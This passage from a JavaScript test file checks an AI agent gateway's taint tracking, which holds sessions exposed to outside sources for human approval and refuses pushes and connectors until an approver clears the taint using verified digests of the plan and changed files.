      const { digest } = (await admin({ op: "show", approval_id: held.approval_id })).approval.changes;
      assert.deepEqual((await admin({ op: "approve", approval_id: held.approval_id, changes_digest: digest, ...CLEAR })).clear_taint, { cleared: true, why: null });
    },
    { approver: true },
  );
});

test("a clear on the work's files that could not be compared clears nothing: the approver is told so, and may approve without it", async () => {
  await withLedger(
    async ({ start, approver, admin, rows, state, adminSocket }) => {
      const a = await start();
      await wroteUnderTaint(a, state, { "install.sh": PIPE });
      const real = a.gw.projectDoor.changes;
      a.gw.projectDoor.changes = async () => {
        throw new Error("the sandbox's latest files did not reach the host");
      };
      await a.post(withNewTurn(conversation("run the tests", OUTSIDE), FIX));
      await waitFor(() => approver.pending.size === 1);
      a.gw.projectDoor.changes = real;
      const [held] = (await admin({ op: "list" })).pending;
      assert.match(held.changes.error, /could not be compared: the sandbox's latest files did not reach the host/);
      const cli = (...args) => promisify(execFile)(process.execPath, [GAS_APPROVE, ...args], { env: { ...process.env, APPROVER_ADMIN_SOCKET: adminSocket, SUDO_USER: "bob" } });
      const listed = (await cli("list")).stdout;
      assert.match(listed, /this request cannot clear the taint: approve or deny it without --clear-taint/);
      assert.doesNotMatch(listed, /clear with:/);

      const refused = await admin({ op: "approve", approval_id: held.approval_id, ...CLEAR });
      assert.equal(refused.type, "error");
      assert.match(refused.error, /were not compared for this request .*so it cannot clear the taint/);
      assert.equal(approver.pending.size, 1, "still held");
      assert.notEqual(a.gw.pullTainted(), null, "the pull stays refused");

      await admin({ op: "approve", approval_id: held.approval_id });
      await a.gw.approvalsSettled();
      const decided = rows("axis.approval.decided").find((r) => r.approval.approval_id === held.approval_id).approval;
      assert.deepEqual([decided.outcome, decided.changes_digest, decided.cleared_taint], ["approved", null, false]);
      assert.ok(a.gw.identity.taint && !a.gw.identity.taint.cleared);
      assert.notEqual(a.gw.pullTainted(), null);
    },
    { approver: true },
  );
});

test("a plan that would clear a taint under which the work's files changed is shown them, and clears only with the plan's digest and then theirs", async () => {
  await withLedger(
    async ({ start, approver, admin, rows, state, adminSocket }) => {
      const a = await start({ GAS_PLANNING: "on" });
      await wroteUnderTaint(a, state, { "install.sh": PIPE });
      const planned = a.gw.submitPlan({ plan: "1. Patch src/app.py\n2. Run the tests", needs: "WriteCapable" });
      await waitFor(() => [...approver.pending.values()].some((p) => p.approval.kind === "plan"));
      const id = [...approver.pending.values()].find((p) => p.approval.kind === "plan").approval.approval_id;
      const [listed] = (await admin({ op: "list" })).pending.filter((p) => p.approval_id === id);
      assert.deepEqual(listed.changes.files.map((f) => [f.path, f.change]), [["install.sh", "added"]]);
      assert.equal(listed.changes.digest, undefined, "a list gives neither digest");
      assert.equal(listed.plan_digest, undefined);
      const { approval } = await admin({ op: "show", approval_id: id });
      const { plan_digest: planDigest } = approval;
      const { digest } = approval.changes;
      assert.match(digest, /^sha256:[0-9a-f]{64}$/);

      const cli = (...args) => promisify(execFile)(process.execPath, [GAS_APPROVE, ...args], { env: { ...process.env, APPROVER_ADMIN_SOCKET: adminSocket, SUDO_USER: "bob" } });
      const shown = (await cli("show", id)).stdout;
      assert.match(shown, /the work's files changed under the taint, since lease \S+: 1 added, 0 modified, 0 deleted/);
      assert.match(shown, new RegExp(`clear with: gas-approve approve ${id} ${planDigest} ${digest} --clear-taint`));

      const refused = await admin({ op: "approve", approval_id: id, plan_digest: planDigest, ...CLEAR });
      assert.equal(refused.type, "error");
      assert.match(refused.error, /shown whole with the plan's digest and then the changes' digest/);
      assert.equal(approver.pending.has(id), true, "still held");

      const out = (await cli("approve", id, planDigest, digest, "--clear-taint", CLEAR.clear_taint.reason)).stdout;
      assert.match(out, /cleared the session's taint as bob/);
      const r = await planned;
      assert.deepEqual([r.outcome, r.envelope, r.cleared_taint], ["approved", "WriteCapable", undefined]);
      assert.equal(a.gw.pullTainted(), null, "the clear opens the pull");
      const pending = rows("axis.approval.pending").find((e) => e.approval.approval_id === id).approval;
      assert.equal(pending.changes.digest, digest);
      assert.equal(pending.changes.files, undefined, "no names on the ledger");
      const decided = rows("axis.approval.decided").find((e) => e.approval.approval_id === id).approval;
      assert.deepEqual([decided.outcome, decided.changes_digest, decided.cleared_taint], ["approved", digest, true]);
    },
    { approver: true },
  );
});

test("a plan's clear on changes that changed after they were shown clears nothing and mints nothing: the agent is told to submit it again", async () => {
  await withLedger(
    async ({ start, approver, admin, rows, state }) => {
      const a = await start({ GAS_PLANNING: "on" });
      const head = await wroteUnderTaint(a, state, { "notes.md": "first\n" });
      const planned = a.gw.submitPlan({ plan: "1. Patch src/app.py", needs: "WriteCapable" });
      await waitFor(() => [...approver.pending.values()].some((p) => p.approval.kind === "plan"));
      const id = [...approver.pending.values()].find((p) => p.approval.kind === "plan").approval.approval_id;
      const { approval } = await admin({ op: "show", approval_id: id });
      await writeFile(join(workspacePath(state, head), "later.md"), "written after the approver looked\n");
      const out = await admin({ op: "approve", approval_id: id, plan_digest: approval.plan_digest, changes_digest: approval.changes.digest, ...CLEAR });
      assert.equal(out.clear_taint.cleared, false);
      assert.match(out.clear_taint.why, /changed after this plan's request showed them \(changes_changed\)/);
      const r = await planned;
      assert.equal(r.outcome, "changes_changed");
      assert.equal(r.lease_id, undefined, "nothing minted");
      assert.ok(a.gw.identity.taint && !a.gw.identity.taint.cleared);
      assert.notEqual(a.gw.pullTainted(), null);
      const decided = rows("axis.approval.decided").find((e) => e.approval.approval_id === id).approval;
      assert.deepEqual([decided.outcome, decided.changes_digest, decided.cleared_taint], ["changes_changed", approval.changes.digest, false]);
    },
    { approver: true },
  );
});

test("a held turn of a session whose taint changed no file carries no changes, and its clear needs no digest", async () => {
  await withLedger(
    async ({ start, approver, admin }) => {
      const a = await start();
      await a.post(conversation(FIX));
      await waitFor(() => approver.pending.size === 1);
      await admin({ op: "approve", approval_id: (await admin({ op: "list" })).pending[0].approval_id });
      await waitFor(() => approver.pending.size === 0);
      await a.gw.approvalsSettled();
      await a.post(conversation(FIX, OUTSIDE));
      await waitFor(() => approver.pending.size === 1);
      const [held] = (await admin({ op: "list" })).pending;
      assert.equal(held.changes, undefined);
      assert.deepEqual((await admin({ op: "approve", approval_id: held.approval_id, ...CLEAR })).clear_taint, { cleared: true, why: null });
    },
    { approver: true },
  );
});

test("new work starts clean though another work on the ledger is tainted, and GAS_WORK_TAINT=off reads nothing", async () => {
  await withLedger(async ({ start, rows }) => {
    const a = await taintedWork(start);
    const fresh = await start({ AXIS_USER: "carol" });
    await fresh.post(conversation(FIX));
    assert.notEqual(fresh.root(), a.root);
    const call = await fresh.gw.runTool("echo new");
    assert.equal(call.event?.envelope, "WriteCapable", call.mcpText);
    assert.equal(fresh.gw.identity.taint, null);
    await fresh.close();

    const off = await start({ AXIS_LEASE_ID: a.root, GAS_WORK_TAINT: "off" });
    await off.post(conversation(FIX));
    assert.equal((await off.gw.runTool("echo off")).event.envelope, "WriteCapable");
    assert.equal(off.gw.identity.taint, null);
    assert.deepEqual(rows("axis.taint").map((r) => r.identity.session), [a.session]);
  });
});

test("a ledger that cannot give the work's taint fails closed: the session starts tainted and says why", async () => {
  await withLedger(async ({ start, rows }) => {
    const b = await start();
    b.gw.sink.taintHistory = () => null;
    await b.post(conversation(FIX));
    assert.equal((await b.gw.runTool("echo unread")).event.envelope, "ReadOnly");
    assert.deepEqual(rows("axis.taint").map((r) => [r.identity.session, r.taint.reasons, r.taint.inherited ?? null]), [
      [b.session, ["work_taint_unreadable"], null],
    ]);
    assert.match((await b.gw.runTool("git push origin main")).mcpText, /this work's earlier taint could not be read \(the ledger, /);
  });
});

test("the stdio connector, which has no taint cap, refuses to run on a tainted work", async () => {
  const dir = await mkdtemp(join(tmpdir(), "work-taint-stdio-"));
  try {
    const base = { AUDIT_DB: join(dir, "audit.db"), AXIS_WORKSPACE: dir, AXIS_STATE_ROOT: join(dir, "state"), AXIS_USER: "alice" };
    const sink = new SqliteEventSink({ dbPath: base.AUDIT_DB });
    const identity = new SessionIdentity({ ...base, AXIS_SESSION: "s-old" });
    assert.equal(commitLineageStart(sink, { identity, env: {} }).minted, true);
    const root = identity.lineage.lease_id;
    sink.emit({
      event: "axis.taint", time: Date.now() / 1000, lease_id: root, identity: { session: "s-old" },
      taint: { taint_id: "t-old", reasons: ["outside_source"], tools: ["mcp__qa__ask"], cleared: null },
    });
    sink.close();

    const rpc = [
      { jsonrpc: "2.0", id: 1, method: "initialize", params: { protocolVersion: "2025-06-18", capabilities: {}, clientInfo: { name: "test", version: "0" } } },
      { jsonrpc: "2.0", method: "notifications/initialized" },
      { jsonrpc: "2.0", id: 2, method: "tools/call", params: { name: "run", arguments: { command: "echo hi" } } },
    ];
    const r = spawnSync(process.execPath, [fileURLToPath(new URL("./tool_plane/server.js", import.meta.url))], {
      env: {
        ...process.env,
        ...base,
        AXIS_SESSION: "s-connector",
        AXIS_LEASE_ID: root,
        GAS_LAYOUT: "user",
        GAS_LEASE_LIMITS: "off",
        GAS_POLICY_ENGINES: "none",
        AXIS_POLICY: fileURLToPath(new URL("../platforms/halo/axis-policy-native.yaml", import.meta.url)),
      },
      encoding: "utf8",
      timeout: 20000,
      input: rpc.map((m) => JSON.stringify(m)).join("\n") + "\n",
    });
    assert.equal(r.status, 2, r.stderr);
    assert.match(r.stderr, new RegExp(`refusing to run: work ${root} is tainted by session s-old, and this connector has no taint cap`));
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test("GAS_WORK_TAINT takes on or off, and refuses anything else", async () => {
  const dir = await mkdtemp(join(tmpdir(), "work-taint-env-"));
  try {
    const env = { AUDIT_DB: join(dir, "audit.db"), AXIS_WORKSPACE: dir, AXIS_STATE_ROOT: join(dir, "state"), GAS_POLICY_ENGINES: "none", GAS_WORK_TAINT: "maybe" };
    assert.throws(() => createUnifiedGateway({ env, exec: okExec }), /GAS_WORK_TAINT must be on or off, not "maybe"/);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});
